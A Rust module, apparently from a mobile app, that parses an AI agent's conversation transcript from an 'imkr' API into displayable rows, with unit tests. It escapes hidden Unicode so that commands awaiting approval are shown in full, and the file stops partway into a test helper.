//! What an agent and its user said, from `/api/conversation` on `imkr
//! remote`: read from the agent's transcript, not off its screen.
//! [`TalkLog`] keeps the entries, applies each change and gives the rows to
//! draw, the tools an agent used between two words folded into one.
//!
//! The texts are an agent's, a program's, another machine's: nothing in them
//! turns the order of a line around or hides in it, and a command is shown
//! with everything in it written out, as it is allowed by how it reads.

use std::collections::HashMap;
use std::hash::{DefaultHasher, Hash, Hasher};
use std::ops::Range;

use crate::client::ClientError;
use crate::markdown::{TextBlock, TextSpan, blocks, whole_blocks};
use crate::sessions::AgentState;
use crate::watch::not_understood;

/// How many entries are kept at most.
const KEPT: usize = 1000;
/// How much of the words of an entry a row has, in bytes; the rest comes
/// with [`ImkrClient::talk_entry`]. The machine cuts there too, unless it
/// is too old for it.
const WORDS: usize = 16 * 1024;
/// How many lines of them. A phone lays a row out in one piece, and one that
/// is some thousand lines tall is slow there, or cannot be drawn at all.
const LINES: usize = 200;
/// How much one part of a row that is shown whole has, in bytes.
const PART: usize = 4 * 1024;
/// How many rows of a table.
const TABLE: usize = 20;

/// A conversation as the app draws it.
#[derive(Debug, Clone, PartialEq, Eq, uniffi::Record)]
pub struct Talk {
    /// Counts up: of two, the one with the higher number is newer.
    pub number: u64,
    /// The agent's name; none when none runs there.
    pub agent: Option<String>,
    pub state: Option<AgentState>,
    /// The agent names no transcript: the one row has the last words on its
    /// screen, and only the terminal shows everything.
    pub off_screen: bool,
    /// What the agent waits for the user to say.
    pub asks: Option<TalkAsk>,
    /// From top to bottom.
    pub rows: Vec<TalkRow>,
    /// There is more before the first row: [`crate::TalkWatch::older`].
    pub older: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, uniffi::Record)]
pub struct TalkRow {
    /// The same as long as the row is there.
    pub id: String,
    /// To ask for it whole with.
    pub order: u64,
    /// Seconds since 1970; 0 when not known.
    pub at: u64,
    /// Words are missing at its end.
    pub cut: bool,
    pub what: TalkWhat,
}

#[derive(Debug, Clone, PartialEq, Eq, uniffi::Enum)]
pub enum TalkWhat {
    /// Something the agent was told.
    Prompt {
        by: TalkBy,
        /// The agent that wrote it, as `imkr msg` takes it.
        address: Option<String>,
        text: String,
        images: u32,
        /// It came while the agent worked.
        queued: bool,
    },
    /// The agent's words; `last`: those that close its turn.
    Said {
        blocks: Vec<TextBlock>,
        last: bool,
    },
    /// What the agent thought, where it tells.
    Thought {
        text: String,
    },
    /// The tools it used one after the other.
    Steps {
        steps: Vec<TalkStep>,
        /// How many files they changed, and by how many lines.
        files: u32,
        added: u32,
        removed: u32,
        failed: u32,
    },
    Note {
        kind: TalkNote,
        text: String,
    },
}

/// Who told the agent something.
#[derive(Debug, Clone, Copy, PartialEq, Eq, uniffi::Enum)]
pub enum TalkBy {
    User,
    /// Another agent.
    Agent,
    /// A background job of its own that ended.
    Job,
    Imkr,
    /// The program it runs in, or what this app does not know.
    Other,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, uniffi::Enum)]
pub enum TalkNote {
    /// The agent summed up what was said and goes on from that.
    Compacted,
    Interrupted,
    Error,
    /// What a command of the agent's own program printed.
    Command,
}

/// A tool the agent used.
#[derive(Debug, Clone, PartialEq, Eq, uniffi::Record)]
pub struct TalkStep {
    pub id: String,
    /// To ask for it whole with.
    pub order: u64,
    pub tool: String,
    /// What it does, in a line.
    pub title: String,
    pub state: StepState,
    /// How long it took.
    pub seconds: Option<u64>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, uniffi::Enum)]
pub enum StepState {
    Running,
    Done,
    Failed,
    /// The user, a rule or a hook did not allow it.
    Refused,
    /// The user interrupted it.
    Stopped,
}

/// A row or a step with all that is known of it.
#[derive(Debug, Clone, PartialEq, Eq, uniffi::Enum)]
pub enum TalkWhole {
    /// The row in parts to draw one below the other, each of a size that can
    /// be laid out at once; all have the same `id`.
    Row { parts: Vec<TalkRow> },
    Step {
        step: TalkStep,
        /// What the tool was given: a command as it is, else JSON.
        input: String,
        result: String,
        files: Vec<TalkFile>,
        /// Even this is not everything: it was too long.
        cut: bool,
    },
}

/// A file a step changed.
#[derive(Debug, Clone, PartialEq, Eq, uniffi::Record)]
pub struct TalkFile {
    pub path: String,
    pub added: u32,
    pub removed: u32,
    pub lines: Vec<TalkLine>,
}

/// A line of a change.
#[derive(Debug, Clone, PartialEq, Eq, uniffi::Record)]
pub struct TalkLine {
    pub kind: LineKind,
    pub text: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, uniffi::Enum)]
pub enum LineKind {
    Added,
    Removed,
    Same,
    /// Where in the file the next lines are.
    Place,
}

/// What an agent waits for the user to say.
#[derive(Debug, Clone, PartialEq, Eq, uniffi::Record)]
pub struct TalkAsk {
    /// Another question has another one.
    pub id: String,
    pub kind: AskKind,
    /// The tool it wants to use; empty when it only asks.
    pub tool: String,
    pub title: String,
    /// The command, or what else the tool would be given.
    pub input: String,
    /// The plan it wants approved.
    pub plan: Vec<TextBlock>,
    pub questions: Vec<TalkQuestion>,
    /// How many characters the machine left out, as it was too long: what is
    /// asked is more than what is shown here. Say so, and offer no yes.
    pub cut: u64,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, uniffi::Enum)]
pub enum AskKind {
    Permission,
    Question,
    Plan,
}

#[derive(Debug, Clone, PartialEq, Eq, uniffi::Record)]
pub struct TalkQuestion {
    pub text: String,
    /// More than one option can be chosen.
    pub many: bool,
    pub options: Vec<TalkOption>,
}

#[derive(Debug, Clone, PartialEq, Eq, uniffi::Record)]
pub struct TalkOption {
    pub label: String,
    pub text: String,
}

/// What is known of a conversation: takes what imkr told, in any order, and
/// gives the rows to draw. No network in it, so that whoever reads a
/// conversation another way than [`crate::TalkWatch`] draws the same.
#[derive(Debug, Default)]
pub struct TalkLog {
    shown: wire::Shown,
    /// By id; `sorted` has them in their order.
    entries: HashMap<String, wire::Entry>,
    cursor: Option<String>,
    older: bool,
    number: u64,
    /// How often it began anew.
    begun: u64,
}

/// From where in which conversation something older is asked for.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TalkBefore {
    id: String,
    begun: u64,
    pub order: u64,
}

impl TalkWhole {
    /// The one entry of `json`, a `/api/conversation` answer to `entry=N`.
    pub fn from_json(json: &str) -> Result<Self, ClientError> {
        let entry = shown_from(json)?.entries.into_iter().next();
        let entry = entry.ok_or_else(|| not_understood(200))?;
        if let wire::What::Call(call) = &entry.what {
            return Ok(Self::Step {
                step: step(&entry, call),
                input: open_text(&call.input),
                result: prose(&call.result),
                files: call.files.iter().map(file).collect(),
                cut: entry.cut > 0,
            });
        }
        let row = row(&entry, false).ok_or_else(|| not_understood(200))?;
        Ok(Self::Row { parts: parts(row) })
    }
}

/// What the machine told. An error says nothing of what was in it.
fn shown_from(json: &str) -> Result<wire::Shown, ClientError> {
    serde_json::from_str(json).map_err(|_| not_understood(200))
}

impl TalkLog {
    /// Applies `json`: what `imkr conversation --json` or
    /// `/api/conversation` gives, whole or since the last cursor.
    pub fn take_json(&mut self, json: &str) -> Result<(), ClientError> {
        self.take(shown_from(json)?);
        Ok(())
    }

    /// Where to go on: the cursor to ask for the next changes with.
    pub fn cursor(&self) -> Option<&str> {
        self.cursor.as_deref()
    }

    /// What to ask with for what was said before the first row.
    pub fn before(&self) -> Option<TalkBefore> {
        let first = self.entries.values().map(|entry| entry.order).min();
        first.filter(|_| self.older).map(|order| TalkBefore {
            id: self.shown.id.clone(),
            begun: self.begun,
            order,
        })
    }

    /// Adds `json`, the answer to `before`. Nothing when another
    /// conversation began in the meantime, or this one anew: between what
    /// was asked for then and the first row now something would be missing.
    pub fn take_older_json(&mut self, before: &TalkBefore, json: &str) -> Result<(), ClientError> {
        let page = shown_from(json)?;
        if self.begun == before.begun && page.id == before.id {
            self.take_older(page, before.order);
        }
        Ok(())
    }

    /// Applies what the stream told.
    fn take(&mut self, mut page: wire::Shown) {
        let entries = std::mem::take(&mut page.entries);
        if page.fresh || page.id != self.shown.id || page.source != self.shown.source {
            self.entries.clear();
            self.older = page.older;
            self.begun += 1;
        }
        self.cursor = page.cursor.take();
        self.shown = page;
        for entry in entries {
            if entry.gone {
                self.entries.remove(&entry.id);
            } else {
                self.entries.insert(entry.id.clone(), entry);
            }
        }
        let over = self.entries.len().saturating_sub(KEPT);
        if over > 0 {
            let oldest: Vec<String> = self.sorted()[..over]
                .iter()
                .map(|entry| entry.id.clone())
                .collect();
            for id in &oldest {
                self.entries.remove(id);
            }
        }
        // No room for what came before.
        self.older &= self.entries.len() < KEPT;
        self.number += 1;
    }

    /// Adds the entries `page` has from before `first`.
    fn take_older(&mut self, page: wire::Shown, first: u64) {
        let room = KEPT.saturating_sub(self.entries.len());
        let mut came: Vec<wire::Entry> = page
            .entries
            .into_iter()
            .filter(|e| !e.gone && e.order < first && !self.entries.contains_key(&e.id))
            .collect();
        came.sort_by_key(|entry| std::cmp::Reverse(entry.order));
        came.truncate(room);
        // Nothing new is the end, or it would be asked for without end.
        self.older = page.older && !came.is_empty() && came.len() < room;
        self.entries
            .extend(came.into_iter().map(|entry| (entry.id.clone(), entry)));
        self.number += 1;
    }

    fn sorted(&self) -> Vec<&wire::Entry> {
        let mut entries: Vec<&wire::Entry> = self.entries.values().collect();
        entries.sort_by_key(|entry| entry.order);
        entries
    }

    /// The conversation as it is drawn.
    pub fn talk(&self) -> Talk {
        let off_screen = self.shown.source != "transcript";
        let rows = if off_screen {
            self.shown
                .answer
                .as_ref()
                .and_then(on_screen)
                .into_iter()
                .collect()
        } else {
            rows(&self.sorted())
        };
        Talk {
            number: self.number,
            agent: self.shown.agent.as_deref().map(open_line),
            state: self.shown.state.as_deref().and_then(state),
            off_screen,
            asks: self.shown.asks.as_ref().map(ask),
            rows,
            older: self.older && !off_screen,
        }
    }
}

/// `/api/state` says `working` for a job in the background and tells it
/// apart elsewhere; here it has its own name.
fn state(name: &str) -> Option<AgentState> {
    if name == "background" {
        return Some(AgentState::Background);
    }
    AgentState::from_name(name)
}

/// The last words on the screen of an agent without a transcript.
fn on_screen(answer: &wire::Answer) -> Option<TalkRow> {
    let text = prose(&answer.text);
    (!text.trim().is_empty()).then(|| TalkRow {
        id: "screen".into(),
        order: 0,
        at: 0,
        cut: false,
        // As it stood there, no Markdown.
        what: TalkWhat::Said {
            blocks: vec![TextBlock::Code { text }],
            last: answer.done,
        },
    })
}

/// The rows of `entries`, calls that follow each other as one.
fn rows(entries: &[&wire::Entry]) -> Vec<TalkRow> {
    let mut rows: Vec<TalkRow> = Vec::new();
    for entry in entries {
        if let wire::What::Call(call) = &entry.what {
            add_step(&mut rows, entry, call);
        } else if let Some(row) = row(entry, true) {
            rows.push(row);
        }
    }
    rows
}

fn add_step(rows: &mut Vec<TalkRow>, entry: &wire::Entry, call: &wire::Call) {
    if !matches!(
        rows.last(),
        Some(TalkRow {
            what: TalkWhat::Steps { .. },
            ..
        })
    ) {
        rows.push(TalkRow {
            id: format!("steps-{}", entry.id),
            order: entry.order,
            at: entry.at / 1000,
            cut: false,
            what: TalkWhat::Steps {
                steps: Vec::new(),
                files: 0,
                added: 0,
                removed: 0,
                failed: 0,
            },
        });
    }
    if let Some(TalkWhat::Steps {
        steps,
        files,
        added,
        removed,
        failed,
    }) = rows.last_mut().map(|row| &mut row.what)
    {
        let step = step(entry, call);
        *failed += u32::from(step.state == StepState::Failed);
        *files = files.saturating_add(count(call.files.len()));
        for file in &call.files {
            *added = added.saturating_add(count(file.added));
            *removed = removed.saturating_add(count(file.removed));
        }
        steps.push(step);
    }
}

/// What is no call as a row, whole or its words cut to what a list has room
/// for; `None` for what has nothing to show, or is from an imkr newer than
/// this app.
fn row(entry: &wire::Entry, brief: bool) -> Option<TalkRow> {
    let mut cut = entry.cut > 0;
    let mut words = |text: &str| {
        let end = if brief {
            beginning(text, WORDS)
        } else {
            text.len()
        };
        cut |= end < text.len();
        prose(&text[..end])
    };
    let what = match &entry.what {
        wire::What::Prompt {
            by,
            address,
            text,
            images,
            queued,
        } => TalkWhat::Prompt {
            by: match by.as_str() {
                "user" => TalkBy::User,
                "agent" => TalkBy::Agent,
                "job" => TalkBy::Job,
                "imkr" => TalkBy::Imkr,
                _ => TalkBy::Other,
            },
            address: address.as_deref().map(open_line),
            text: words(text),
            images: count(*images),
            queued: *queued,
        },
        wire::What::Said { text, last } => TalkWhat::Said {
            blocks: blocks(&words(text), prose),
            last: *last,
        },
        // Most thoughts do not tell what; some hold what it said in between.
        wire::What::Thought { text } if text.trim().is_empty() => return None,
        wire::What::Thought { text } => TalkWhat::Thought { text: words(text) },
        wire::What::Note { note, text } => TalkWhat::Note {
            kind: match note.as_str() {
                "compacted" => TalkNote::Compacted,
                "interrupted" => TalkNote::Interrupted,
                "error" => TalkNote::Error,
                "command" => TalkNote::Command,
                _ => return None,
            },
            text: words(text),
        },
        wire::What::Call(_) | wire::What::Unknown => return None,
    };
    Some(TalkRow {
        id: format!("row-{}", entry.id),
        order: entry.order,
        at: entry.at / 1000,
        cut,
        what,
    })
}

/// Where the first `LINES` lines of `text` end, or its first `most` bytes.
fn beginning(text: &str, most: usize) -> usize {
    let text = &text[..text.floor_char_boundary(most)];
    let last = text.match_indices('\n').nth(LINES - 1);
    last.map_or(text.len(), |(at, _)| at)
}

/// Where the parts of `text` are, each of at most `LINES` lines and `PART`
/// bytes: it ends with a line, else with a word, if it has one. The line
/// break between two parts belongs to neither.
fn pieces(text: &str) -> Vec<Range<usize>> {
    let mut pieces = Vec::new();
    let mut from = 0;
    loop {
        let rest = &text[from..];
        let end = beginning(rest, PART);
        if end == rest.len() {
            pieces.push(from..text.len());
            return pieces;
        }
        let (to, next) = if rest[end..].starts_with('\n') {
            (end, end + 1)
        } else if let Some(at) = rest[..end].rfind('\n') {
            (at, at + 1)
        } else {
            let at = rest[..end].rfind(' ').map_or(end, |at| at + 1);
            (at, at)
        };
        pieces.push(from..from + to);
        from += next;
    }
}

/// `row` in parts that can each be laid out at once.
fn parts(row: TalkRow) -> Vec<TalkRow> {
    let texts = |text: &str| -> Vec<String> {
        let pieces = pieces(text).into_iter();
        pieces.map(|piece| text[piece].to_owned()).collect()
    };
    let whats: Vec<TalkWhat> = match row.what {
        TalkWhat::Prompt {
            by,
            address,
            text,
            images,
            queued,
        } => {
            let texts = texts(&text);
            let last = texts.len() - 1;
            let part = |(at, text)| TalkWhat::Prompt {
                by,
                address: address.clone(),
                text,
                // They stand below the text.
                images: if at == last { images } else { 0 },
                queued,
            };
            texts.into_iter().enumerate().map(part).collect()
        }
        TalkWhat::Said { blocks, last } => {
            let blocks = blocks.into_iter().flat_map(block_parts);
            let part = |block| TalkWhat::Said {
                blocks: vec![block],
                last,
            };
            blocks.map(part).collect()
        }
        TalkWhat::Thought { text } => {
            let part = |text| TalkWhat::Thought { text };
            texts(&text).into_iter().map(part).collect()
        }
        TalkWhat::Note { kind, text } => {
            let part = |text| TalkWhat::Note { kind, text };
            texts(&text).into_iter().map(part).collect()
        }
        steps @ TalkWhat::Steps { .. } => vec![steps],
    };
    let part = |what| TalkRow {
        id: row.id.clone(),
        what,
        ..row
    };
    whats.into_iter().map(part).collect()
}

/// `block` in parts of its kind; what follows a list item's marker goes on
/// without one.
fn block_parts(block: TextBlock) -> Vec<TextBlock> {
    match block {
        TextBlock::Code { text } => pieces(&text)
            .into_iter()
            .map(|piece| TextBlock::Code {
                text: text[piece].to_owned(),
            })
            .collect(),
        TextBlock::Heading { level, spans } => span_parts(spans)
            .map(|spans| TextBlock::Heading { level, spans })
            .collect(),
        TextBlock::Paragraph { depth, spans } => span_parts(spans)
            .map(|spans| TextBlock::Paragraph { depth, spans })
            .collect(),
        TextBlock::Quote { spans } => span_parts(spans)
            .map(|spans| TextBlock::Quote { spans })
            .collect(),
        TextBlock::Item {
            depth,
            marker,
            spans,
        } => {
            let mut parts = span_parts(spans);
            let first = TextBlock::Item {
                depth,
                marker,
                spans: parts.next().unwrap_or_default(),
            };
            let rest = parts.map(|spans| TextBlock::Paragraph { depth, spans });
            std::iter::once(first).chain(rest).collect()
        }
        TextBlock::Table { head, rows } if rows.len() > TABLE => rows
            .chunks(TABLE)
            .map(|rows| TextBlock::Table {
                head: head.clone(),
                rows: rows.to_vec(),
            })
            .collect(),
        TextBlock::Table { .. } | TextBlock::Rule => vec![block],
    }
}

/// `spans` in parts, each with its own looks.
fn span_parts(spans: Vec<TextSpan>) -> impl Iterator<Item = Vec<TextSpan>> {
    let text: String = spans.iter().map(|span| span.text.as_str()).collect();
    pieces(&text).into_iter().map(move |piece| {
        let mut end = 0;
        let part = spans.iter().filter_map(|span| {
            let from = end;
            end += span.text.len();
            let here = piece.start.max(from)..piece.end.min(end);
            (here.start < here.end).then(|| TextSpan {
                text: span.text[here.start - from..here.end - from].to_owned(),
                ..span.clone()
            })
        });
        part.collect()
    })
}

fn step(entry: &wire::Entry, call: &wire::Call) -> TalkStep {
    TalkStep {
        id: entry.id.clone(),
        order: entry.order,
        tool: open_line(&call.tool),
        title: open_line(&call.title),
        state: match call.state.as_str() {
            "running" => StepState::Running,
            "failed" => StepState::Failed,
            "refused" => StepState::Refused,
            "stopped" => StepState::Stopped,
            _ => StepState::Done,
        },
        seconds: call
            .ended
            .and_then(|ended| ended.checked_sub(entry.at))
            .filter(|_| entry.at > 0)
            .map(|millis| millis / 1000),
    }
}

fn file(file: &wire::File) -> TalkFile {
    let line = |line: &str| {
        let (kind, text) = match line.as_bytes().first() {
            Some(b'+') => (LineKind::Added, &line[1..]),
            Some(b'-') => (LineKind::Removed, &line[1..]),
            Some(b'@') => (LineKind::Place, line),
            Some(b' ') => (LineKind::Same, &line[1..]),
            _ => (LineKind::Same, line),
        };
        TalkLine {
            kind,
            text: open_line(text),
        }
    };
    TalkFile {
        path: open_line(&file.path),
        added: count(file.added),
        removed: count(file.removed),
        lines: file.patch.lines().map(line).collect(),
    }
}

fn ask(asks: &wire::Asks) -> TalkAsk {
    let kind = match asks.kind.as_str() {
        "permission" => AskKind::Permission,
        "plan" => AskKind::Plan,
        _ => AskKind::Question,
    };
    let mut hasher = DefaultHasher::new();
    asks.hash(&mut hasher);
    TalkAsk {
        id: format!("{:016x}", hasher.finish()),
        kind,
        tool: open_line(&asks.tool),
        title: open_line(&asks.title),
        input: if kind == AskKind::Plan {
            String::new()
        } else {
            open_text(&asks.input)
        },
        plan: if kind == AskKind::Plan {
            with_addresses(whole_blocks(&open_text(&asks.input), open_text))
        } else {
            Vec::new()
        },
        questions: asks
            .questions
            .iter()
            .map(|question| TalkQuestion {
                text: open_text(&question.text),
                many: question.many,
                options: question
                    .options
                    .iter()
                    .map(|option| TalkOption {
                        label: open_line(&option.label),
                        text: open_text(&option.text),
                    })
                    .collect(),
            })
            .collect(),
        cut: asks.cut.unwrap_or_else(|| u64::from(asks.may_be_cut())),
    }
}

/// `blocks` with the address behind each link that is not shown as its
/// address: who approves a plan sees where it leads.
fn with_addresses(mut blocks: Vec<TextBlock>) -> Vec<TextBlock> {
    for block in &mut blocks {
        match block {
            TextBlock::Heading { spans, .. }
            | TextBlock::Paragraph { spans, .. }
            | TextBlock::Item { spans, .. }
            | TextBlock::Quote { spans } => add_addresses(spans),
            TextBlock::Table { head, rows } => {
                let cells = rows.iter_mut().flat_map(|row| &mut row.cells);
                head.iter_mut()
                    .chain(cells)
                    .for_each(|cell| add_addresses(&mut cell.spans));
            }
            TextBlock::Code { .. } | TextBlock::Rule => {}
        }
    }
    blocks
}

fn add_addresses(spans: &mut Vec<TextSpan>) {
    let all = std::mem::take(spans);
    // One link can be several spans, each in its own looks.
    for link in all.chunk_by(|a, b| a.link == b.link) {
        spans.extend_from_slice(link);
        let Some(address) = &link[0].link else {
            continue;
        };
        if link
            .iter()
            .map(|span| span.text.as_str())
            .collect::<String>()
            != *address
        {
            spans.push(TextSpan {
                text: format!(" ({address})"),
                ..TextSpan::default()
            });
        }
    }
}

fn count(n: usize) -> u32 {
    u32::try_from(n).unwrap_or(u32::MAX)
}

/// Whether `c` hides or turns the order of a line around (imkr's
/// `plain::is_unseen`). Not the joiner that emoji are made with.
fn is_unseen(c: char) -> bool {
    matches!(c, '\u{ad}' | '\u{34f}' | '\u{200b}' | '\u{200c}' | '\u{200e}' | '\u{200f}' | '\u{feff}'
        | '\u{61c}' | '\u{180e}' | '\u{115f}' | '\u{1160}' | '\u{2800}' | '\u{3164}' | '\u{ffa0}'
        | '\u{2028}'..='\u{202e}' | '\u{2060}'..='\u{206f}'
        | '\u{17b4}' | '\u{17b5}' | '\u{1d173}'..='\u{1d17a}' | '\u{e0000}'..='\u{e01ef}')
}

/// Words to read: line breaks and tabs stay, what steers or hides goes.
pub(crate) fn prose(text: &str) -> String {
    text.chars()
        // Between the letters of some languages there is one that belongs.
        .filter(|c| matches!(c, '\n' | '\t' | '\u{200c}') || !(c.is_control() || is_unseen(*c)))
        .collect()
}

/// A command or a question in full view: what a screen would not show is
/// written out. Line breaks stay.
fn open_text(text: &str) -> String {
    let mut shown = String::with_capacity(text.len());
    for c in text.chars() {
        if !matches!(c, '\n' | '\t') && (c.is_control() || is_unseen(c)) {
            shown.extend(c.escape_default());
        } else {
            shown.push(c);
        }
    }
    shown
}

/// `open_text` in a single line.
fn open_line(text: &str) -> String {
    open_text(text).replace(['\n', '\t'], " ")
}

/// The conversation as imkr sends it (`src/conversation/model.rs` and
/// `page.rs` there). What a newer one adds is skipped.
mod wire {
    use serde::Deserialize;

    #[derive(Debug, Default, Deserialize)]
    #[serde(default)]
    pub struct Shown {
        pub agent: Option<String>,
        pub state: Option<String>,
        pub source: String,
        pub asks: Option<Asks>,
        pub id: String,
        pub fresh: bool,
        pub cursor: Option<String>,
        pub older: bool,
        pub answer: Option<Answer>,
        pub entries: Vec<Entry>,
    }

    #[derive(Debug, Deserialize)]
    pub struct Answer {
        pub text: String,
        pub done: bool,
    }

    #[derive(Debug, Deserialize)]
    pub struct Entry {
        pub id: String,
        pub order: u64,
        #[serde(default)]
        pub at: u64,
        #[serde(default)]
        pub gone: bool,
        #[serde(default)]
        pub cut: usize,
        #[serde(flatten)]
        pub what: What,
    }

    #[derive(Debug, Deserialize)]
    #[serde(tag = "kind", rename_all = "kebab-case")]
    pub enum What {
        Prompt {
            by: String,
            address: Option<String>,
            text: String,
            #[serde(default)]
            images: usize,
            #[serde(default)]
            queued: bool,
        },
        Said {
            text: String,
            #[serde(default)]
            last: bool,
        },
        Thought {
            #[serde(default)]
            text: String,
        },
        Call(Box<Call>),
        Note {
            note: String,
            #[serde(default)]
            text: String,
        },
        #[serde(other)]
        Unknown,
    }

    #[derive(Debug, Deserialize)]
    pub struct Call {
        pub tool: String,
        #[serde(default)]
        pub title: String,
        #[serde(default)]
        pub input: String,
        pub state: String,
        pub ended: Option<u64>,
        #[serde(default)]
        pub result: String,
        #[serde(default)]
        pub files: Vec<File>,
    }

    #[derive(Debug, Deserialize)]
    pub struct File {
        pub path: String,
        #[serde(default)]
        pub added: usize,
        #[serde(default)]
        pub removed: usize,
        #[serde(default)]
        pub patch: String,
    }

    #[derive(Debug, Default, Hash, Deserialize)]
    #[serde(default)]
    pub struct Asks {
        pub kind: String,
        pub tool: String,
        pub title: String,
        pub input: String,
        pub questions: Vec<Question>,
        /// 0.21.228 cut without saying so.
        pub cut: Option<u64>,
    }

    impl Asks {
        /// Whether a text of it is as long as 0.21.228 kept at most.
        pub fn may_be_cut(&self) -> bool {
            let options = self.questions.iter().flat_map(|q| &q.options);
            let mut texts = [&self.title, &self.input]
                .into_iter()
                .chain(self.questions.iter().map(|q| &q.text))
                .chain(options.map(|option| &option.text));
            texts.any(|text| text.chars().count() >= 2000)
        }
    }

    #[derive(Debug, Default, Hash, Deserialize)]
    #[serde(default)]
    pub struct Question {
        pub text: String,
        pub many: bool,
        pub options: Vec<Choice>,
    }

    #[derive(Debug, Default, Hash, Deserialize)]
    #[serde(default)]
    pub struct Choice {
        pub label: String,
        pub text: String,
    }
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use serde_json::{Value, json};

    pub(crate) fn prompt(order: u64, text: &str) -> Value {
        json!({"kind": "prompt", "id": format!("e{order}"), "order": order, "rev": 1,
               "at": 5000, "by": "user", "text": text})
    }

    pub(crate) fn call(order: u64, state: &str, files: &Value) -> Value {
        json!({"kind": "call", "id": format!("e{order}"), "order": order, "rev": 1, "at": 5000,
               "tool": "Bash", "title": "Build", "input": "make", "state": state,
               "ended": 8500, "files": files})
    }

    fn page(entries: &[Value], more: &Value) -> wire::Shown {
        let mut page = json!({"source": "transcript", "id": "a", "cursor": "c", "older": false,
                              "state": "working", "agent": "claude", "entries": entries});
        for (key, value) in more.as_object().unwrap() {
            page[key] = value.clone();
        }
        serde_json::from_value(page).unwrap()
    }

    pub(crate) fn ids(talk: &Talk) -> Vec<&str> {
        talk.rows.iter().map(|row| row.id.as_str()).collect()
    }

    #[test]
    fn changes_are_merged_by_id_and_sorted_by_order() {
        let mut kept = TalkLog::default();
        kept.take(page(
            &[prompt(3, "three"), prompt(1, "one")],
            &json!({"fresh": true}),
        ));
        kept.take(page(&[prompt(2, "two"), prompt(3, "changed")], &json!({})));
        let talk = kept.talk();
        assert_eq!(ids(&talk), ["row-e1", "row-e2", "row-e3"]);
        assert!(
            matches!(&talk.rows[2].what, TalkWhat::Prompt { text, .. } if text == "changed"),
            "{talk:?}"
        );
        assert_eq!(talk.rows[0].at, 5, "seconds");
        // Gone back over: not there any more.
        let mut gone = prompt(3, "");
        gone["gone"] = json!(true);
        kept.take(page(&[gone], &json!({})));
        assert_eq!(ids(&kept.talk()), ["row-e1", "row-e2"]);
        // Another conversation in the pane: nothing of the one before.
        kept.take(page(&[prompt(9, "new")], &json!({"id": "b"})));
        assert_eq!(ids(&kept.talk()), ["row-e9"]);
    }

    #[test]
    fn calls_that_follow_each_other_are_one_row() {
        let files = json!([{"path": "a.rs", "added": 84, "removed": 12, "patch": ""}]);
        let entries = [
            prompt(1, "go"),
            call(2, "done", &files),
            call(3, "failed", &json!([])),
            // Tells nothing, so it does not part them.
            json!({"kind": "thought", "id": "t", "order": 4, "text": " "}),
            call(5, "refused", &files),
            json!({"kind": "said", "id": "s", "order": 6, "text": "**Done**", "last": true}),
            call(7, "running", &json!([])),
        ];
        let mut kept = TalkLog::default();
        kept.take(page(&entries, &json!({"fresh": true})));
        let talk = kept.talk();
        assert_eq!(ids(&talk), ["row-e1", "steps-e2", "row-s", "steps-e7"]);
        let TalkWhat::Steps {
            steps,
            files,
            added,
            removed,
            failed,
        } = &talk.rows[1].what
        else {
            panic!("{talk:?}");
        };
        assert_eq!(
            (steps.len(), *files, *added, *removed, *failed),
            (3, 2, 168, 24, 1)
        );
        assert_eq!(steps[0].seconds, Some(3));
        assert_eq!(steps[2].state, StepState::Refused);
    }

    /// Apps end when two rows have one id, and an agent can write its ids.
    #[test]
    fn no_id_an_agent_writes_makes_two_rows_the_same() {
        let named = |id: &str, mut entry: Value, order: u64| {
            entry["id"] = json!(id);
            entry["order"] = json!(order);
            entry
        };
        let entries = [
            named("x", call(1, "done", &json!([])), 1),
            named("steps-x", prompt(2, "a"), 2),
            named("row-x", prompt(3, "b"), 3),
            named("screen", prompt(4, "c"), 4),
        ];
        let mut kept = TalkLog::default();
        kept.take(page(&entries, &json!({"fresh": true})));
        let talk = kept.talk();
        let rows = ids(&talk);
        assert_eq!(rows.len(), 4);
        let different: std::collections::HashSet<&&str> = rows.iter().collect();
        assert_eq!(different.len(), 4, "{rows:?}");
        assert!(!rows.contains(&"screen"), "{rows:?}");
    }

    /// What a newer imkr tells is left out, not an error.
    #[test]
    fn what_this_app_does_not_know_is_skipped() {
        let entries = [
            json!({"kind": "hologram", "id": "h", "order": 1, "beam": [1]}),
            json!({"kind": "note", "id": "n", "order": 2, "note": "unheard-of"}),
            json!({"kind": "prompt", "id": "p", "order": 3, "by": "ghost", "text": "boo"}),
        ];
        let mut kept = TalkLog::default();
        kept.take(page(&entries, &json!({"fresh": true, "state": "dreaming"})));
        let talk = kept.talk();
        assert_eq!(ids(&talk), ["row-p"]);
        assert_eq!(talk.state, None);
        assert!(matches!(
            talk.rows[0].what,
            TalkWhat::Prompt {
                by: TalkBy::Other,
                ..
            }
        ));
    }

    #[test]
    fn a_job_in_the_background_is_a_state_of_its_own() {
        let mut kept = TalkLog::default();
        kept.take(page(&[], &json!({"state": "background"})));
        assert_eq!(kept.talk().state, Some(AgentState::Background));
    }

    /// 0.21.228 cut a question at 2000 characters and did not say so.
    #[test]
    fn a_question_cut_by_an_old_machine_counts_as_cut() {
        let cut = |length: usize, more: Value| {
            let mut asks = json!({"kind": "permission", "tool": "Bash", "title": "Run tests",
                                  "input": format!("npm test{}", " ".repeat(length - 8))});
            asks.as_object_mut()
                .unwrap()
                .extend(more.as_object().unwrap().clone());
            let mut kept = TalkLog::default();
            kept.take(page(&[], &json!({"asks": asks})));
            kept.talk().asks.unwrap().cut
        };
        assert!(cut(2000, json!({})) > 0);
        assert_eq!(cut(1999, json!({})), 0);
        // Told that it is whole.
        assert_eq!(cut(2000, json!({"cut": 0})), 0);
    }

    /// It began anew while older rows were on their way: what they end at
    /// is not where it begins now.
    #[test]
    fn older_rows_from_before_a_fresh_start_leave_no_gap() {
        let fresh = json!({"fresh": true, "older": true});
        let mut kept = TalkLog::default();
        kept.take(page(&[prompt(50, "a")], &fresh));
        let before = kept.before().unwrap();
        kept.take(page(&[prompt(200, "b")], &fresh));
        let older = json!({"source": "transcript", "id": "a", "older": false,
                           "entries": [prompt(49, "c")]});
        kept.take_older_json(&before, &older.to_string()).unwrap();
        let talk = kept.talk();
        assert!(talk.older && ids(&talk) == ["row-e200"], "{talk:?}");
    }

    /// What the card of a plan shows.
    fn card(plan: &str) -> (u64, String) {
